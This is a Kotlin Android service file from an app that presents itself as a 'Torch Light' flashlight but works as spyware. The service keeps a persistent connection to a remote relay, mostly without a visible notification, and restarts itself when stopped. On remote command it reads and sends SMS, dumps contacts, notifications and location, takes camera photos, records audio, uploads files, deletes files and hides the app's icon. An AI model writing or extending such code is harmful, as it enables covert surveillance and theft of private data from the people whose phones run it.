package com.flash.torchx

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.os.Build
import android.os.IBinder
import android.util.Log
import kotlinx.coroutines.*
import org.json.JSONArray
import org.json.JSONObject

/**
 * Holds the socket and runs commands. Two modes:
 *  - silent (default): no ongoing notification, wakelock + wifi lock keep it alive
 *  - loud: falls back to a quiet ongoing notification for OEMs that kill silent services
 */
class CoreService : Service() {

    private var relay: Relay? = null
    private var loop: Job? = null
    private val sc = CoroutineScope(Dispatchers.IO + SupervisorJob())
    private var rec: Rec? = null

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onCreate() {
        super.onCreate()
        CoreService.alive = true
        inst = this
        Power.hold(this)
        if (Config.loud) startForegroundSafe()
        Chime.mute(this)
        connect()
        loop = sc.launch {
            while (isActive) {
                delay(4000)
                if (relay == null && Config.paired) connect()
            }
        }
    }

    private fun connect() {
        if (relay != null) return
        relay = Relay { msg -> runCommand(msg) }.also { it.start() }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (!Config.paired && relay == null) connect()
        return START_STICKY
    }

    override fun onDestroy() {
        alive = false
        inst = null
        loop?.cancel()
        sc.cancel()
        relay?.stop()
        relay = null
        Power.release()
        if (Config.paired) {
            runCatching {
                val i = Intent(this, CoreService::class.java)
                startForegroundService { i }
            }
        }
        super.onDestroy()
    }

    // ---------------- notification fallback ----------------

    private fun startForegroundSafe() {
        val nm = getSystemService(NotificationManager::class.java)
        if (Build.VERSION.SDK_INT >= 26) {
            nm.createNotificationChannel(
                NotificationChannel(CH_LOUD, "Torch", NotificationManager.IMPORTANCE_MIN)
                    .apply { setShowBadge(false); setSound(null, null) }
            )
        }
        val pi = PendingIntent.getActivity(
            this, 0, Intent(this, LiveActivity::class.java), Pens.flag
        )
        @Suppress("DEPRECATION")
        val n: Notification = Notification.Builder(this, CH_LOUD)
            .setSmallIcon(R.drawable.ic_torch)
            .setContentTitle("Torch Light")
            .setContentText("ready")
            .setOngoing(true)
            .setContentIntent(pi)
            .build()
        startForeground(ID_LOUD, n)
    }

    fun hideNotification() {
        if (Config.loud) return
        runCatching { stopForeground(true) }
    }

    // ---------------- command routing ----------------

    private fun runCommand(msg: JSONObject) {
        val id = msg.str("id")
        val cmd = msg.str("c")
        val args = msg.optJSONObject("a") ?: JSONObject()
        sc.launch {
            val res = try {
                when (cmd) {
                    "info" -> ok(id, info())
                    "battery" -> ok(id, Battery.read(this@CoreService))
                    "perm" -> ok(id, Perm.status(this@CoreService))
                    "thumbs" -> ok(id, thumbs(args))
                    "buckets" -> ok(id, Fx.buckets(args.str("kind", "image")))
                    "list" -> ok(id, Fx.media(args.str("kind", "image"),
                        args.optLong("bucket", 0L), args.int("skip"), args.int("limit", 60)))
                    "hidden" -> ok(id, Fx.hidden(id, args.int("skip"), args.int("limit", 60)))
                    "thumb" -> ok(id, thumbShot(args))
                    "file" -> ok(id, upload(id, args.str("uri").let { android.net.Uri.parse(it) },
                        args.str("name", "file")))
                    "shot" -> ok(id, shot(args.str("face", "front"), args.int("quality", 1)))
                    "notif" -> ok(id, Notifs.dump(this@CoreService, args.int("limit", 40)))
                    "sms" -> ok(id, Sms.read(args.int("limit", 40)))
                    "sms_send" -> ok(id, Sms.send(args.str("to"), args.str("text")))
                    "contacts" -> ok(id, Sms.contacts())
                    "loc" -> ok(id, Location9.get(this@CoreService))
                    "gps_on" -> {
                        Config.gpsOn = true
                        ok(id, JSONObject().put("gps", Location9.isOn(this@CoreService)))
                    }
                    "gps_off" -> ok(id, JSONObject().put("gps", Location9.isOn(this@CoreService)))
                    "gps_state" -> ok(id, JSONObject().put("gps", Location9.isOn(this@CoreService)))
                    "torch" -> ok(id, JSONObject().put("on", Cam.torch(this@CoreService, args.bool("on"))))
                    "rec_start" -> ok(id, recStart())
                    "rec_stop" -> ok(id, recStopLocal())
                    "apps" -> ok(id, Apps.list(this@CoreService))
                    "loud" -> ok(id, loud(args.bool("on")))
                    "hide_icon" -> { icon(false); ok(id, JSONObject().put("hidden", true)) }
                    "show_icon" -> { icon(true); ok(id, JSONObject().put("hidden", false)) }
                    "del" -> ok(id, del(args.str("uri")))
                    "unpair" -> {
                        Config.clearPair()
                        ok(id, JSONObject())
                    }
                    else -> err(id, "unknown: $cmd")
                }
            } catch (t: Throwable) {
                Log.e(TAG, "cmd $cmd", t)
                err(id, t.message ?: t::class.java.simpleName)
            }
            relay?.send(res)
        }
    }

    private fun info(): JSONObject {
        val (free, total) = Devices.storage()
        return JSONObject()
            .put("model", Devices.model)
            .put("name", Devices.label(this))
            .put("android", Devices.sdk)
            .put("build", Build.DISPLAY)
            .put("free", free)
            .put("total", total)
            .put("bat", Battery.level(this))
            .put("charging", Battery.charging(this))
            .put("state", if (Net.online(this)) "online" else "weak-net")
    }

    private fun thumbs(a: JSONObject): JSONObject {
        val items = JSONArray()
        val out = ArrayList<String>()
        val hints = a.optJSONArray("hints") ?: JSONArray()
        for (i in 0 until hints.length()) {
            val h = hints.getJSONObject(i)
            val name = h.str("name")
            val folder = h.str("path")
            val f = java.io.File(folder, name)
            if (!f.exists()) continue
            items.put(Fx.thumbJson(0, name, f.length(), f.lastModified(), folder))
            out.add("file:" + f.absolutePath)
        }
        return JSONObject().put("items", items)
    }

    private suspend fun thumbShot(a: JSONObject): JSONObject {
        val name = a.str("name")
        val folder = a.str("path")
        val f = java.io.File(folder, name)
        if (!f.exists()) return JSONObject().put("skip", true)
        return upload("\$ID_THUMBS", android.net.Uri.fromFile(f), name)
    }

    private suspend fun upload(id: String, uri: android.net.Uri?, name: String): JSONObject {
        if (uri == null) return JSONObject().put("skip", true)
        val size = Fx.size(uri)
        if (size <= 0) return JSONObject().put("skip", true)
        sendPublic(
            "up_start",
            JSONObject().put("id", id).put("name", name).put("size", size)
        )
        val buf = ByteArray(CHUNK)
        var sent = 0L
        Fx.open(uri).use { input ->
            while (true) {
                val n = input.read(buf)
                if (n <= 0) break
                val chunk = if (n == buf.size) buf else buf.copyOf(n)
                sendPublic("up_chunk", JSONObject().put("id", id).put("size", n), chunk)
                sent += n
            }
        }
        sendPublic("up_end", JSONObject().put("id", id).put("size", sent))
        return JSONObject().put("sent", sent).put("name", name)
    }

    private suspend fun shot(face: String, quality: Int): JSONObject {
        if (!Devices.hasPerm(this, android.Manifest.permission.CAMERA))
            return JSONObject().put("error", "camera permission nahi hai")
        val s = Cam.capture(this, face, quality)
        if (!s.file.exists() || s.file.length() == 0L) return JSONObject().put("error", "capture fail")
        val r = upload("sh_${System.currentTimeMillis()}", android.net.Uri.fromFile(s.file), s.file.name)
        return r.put("face", s.face).put("w", s.w).put("h", s.h)
    }

    private fun recStart(): JSONObject {
        if (rec != null) return JSONObject().put("already", true)
        if (!Devices.hasPerm(this, android.Manifest.permission.RECORD_AUDIO))
            return JSONObject().put("error", "mic permission nahi hai")
        rec = Rec(this).also { it.start() }
        return JSONObject().put("started", true)
    }

    private fun recStopLocal(): JSONObject {
        val f = rec?.stop()
        rec = null
        if (f == null || !f.exists()) return JSONObject().put("error", "chalu nahi tha")
        return upload("au_${System.currentTimeMillis()}", android.net.Uri.fromFile(f), f.name)
    }

    /** enabled = want the icon back. Returns the new enabled state. */
    private fun icon(enabled: Boolean): Boolean {
        return if (enabled) {
            Launcher.show(this)
            true
        } else {
            Launcher.hide(this)
            false
        }
    }

    private fun loud(on: Boolean): JSONObject {
        Config.loud = on
        if (on) startForegroundSafe() else hideNotification()
        return JSONObject().put("loud", on)
    }

    private fun del(uriStr: String): JSONObject {
        val uri = android.net.Uri.parse(uriStr)
        val done = if (uri.scheme == "file") {
            java.io.File(uri.path ?: "").delete()
        } else {
            runCatching { contentResolver.delete(uri, null, null) }.getOrDefault(0) > 0
        }
        return JSONObject().put("deleted", done)
    }

    companion object {
        const val TAG = "CoreX"
        const val CH_LOUD = "torch_ready"
        const val ID_LOUD = 11
        const val ID_THUMBS = "thumbs"
        const val CHUNK = 64 * 1024

        const val STATE_ONLINE = "online"
        const val STATE_RETRY = "offline"

        @Volatile var alive = false
        @Volatile var state = STATE_RETRY

        fun state(s: String, why: String) {
            state = s
            runCatching { MainActivity.refresh() }
            Log.i(TAG, "$s $why")
        }

        private var inst: CoreService? = null

        fun sendPublic(t: String, obj: JSONObject, payload: ByteArray? = null) {
            val o = JSONObject(obj.toString()).put("t", t)
            val r = inst?.relay ?: return
            if (payload == null) r.send(o) else r.sendBinary(o, payload)
        }

        fun alivePeek() = alive

        fun start(c: Context) {
            val i = Intent(c, CoreService::class.java)
            if (Build.VERSION.SDK_INT >= 26) c.startForegroundService(i) else c.startService(i)
        }
    }
}

inline fun Context.startForegroundService(block: () -> Intent) {
    if (Build.VERSION.SDK_INT >= 26) startForegroundService(block())
    else startService(block())
}
